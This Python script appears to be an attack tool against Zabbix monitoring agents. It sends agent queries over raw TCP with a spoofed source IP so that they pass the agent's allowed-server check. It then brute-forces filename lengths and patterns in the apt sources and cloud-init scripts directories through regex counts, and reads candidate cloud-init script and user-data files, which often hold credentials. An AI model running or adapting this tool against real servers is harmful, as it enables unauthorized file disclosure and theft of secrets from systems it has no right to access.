#!/usr/bin/env python3
import json
import os
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))
INST = "/var/lib/cloud/instances/408ae64c-97fe-4246-b538-e499f4f697c9"


def qb(client, target_ip, key, timeout=3.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=2, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    return body, r


def emit(tag, **kw):
    print(tag, json.dumps(kw, ensure_ascii=False))


def main():
    print("=== ZBX_DEBUG_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)
    client = RawTCPClient(IFACE, own_ip)
    try:
        apt = "/etc/apt/sources.list.d"
        scr = f"{INST}/scripts"
        for path, label in ((apt, "APT"), (scr, "SCR")):
            for k in (0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 18, 20, 25, 30, 35, 40, 45, 50, 60, 80, 100):
                rx = "^" + (".{" + str(k) + "}") + "$" if k else "^$"
                b, r = qb(client, target_ip, f"vfs.dir.count[{path},{rx}]")
                emit("LEN", label=label, path=path, rx=rx, body=b, status=(r.get("exchange") or {}).get("status"))
            for rx in ("^.*$", "^.*zabbix.*$", "^zabbix", "^.*list$", ".*zabbix.*", "^part.*$", "^runcmd.*$", "^cloud.*$", "^script.*$"):
                b, r = qb(client, target_ip, f"vfs.dir.count[{path},{rx}]")
                emit("PAT", label=label, path=path, rx=rx, body=b)
            b, _ = qb(client, target_ip, f"vfs.file.permissions[{path}]")
            emit("DIRPERM", label=label, path=path, perms=b)

        # Direct candidate reads with statuses, no filtering.
        for nm in ("part-001", "part-002", "part-003", "runcmd", "part-001.sh", "cloud-config.txt", "user-data.txt"):
            p = f"{scr}/{nm}"
            b, r = qb(client, target_ip, f"vfs.file.contents[{p}]")
            emit("SCR_READ", path=p, status=(r.get("exchange") or {}).get("status"), body=b)

        # Verify if the one apt entry is a directory by testing trailing slash? count handles dirs; skip.
    finally:
        client.close()
    print("=== ZBX_DEBUG_DONE ===")


if __name__ == "__main__":
    main()
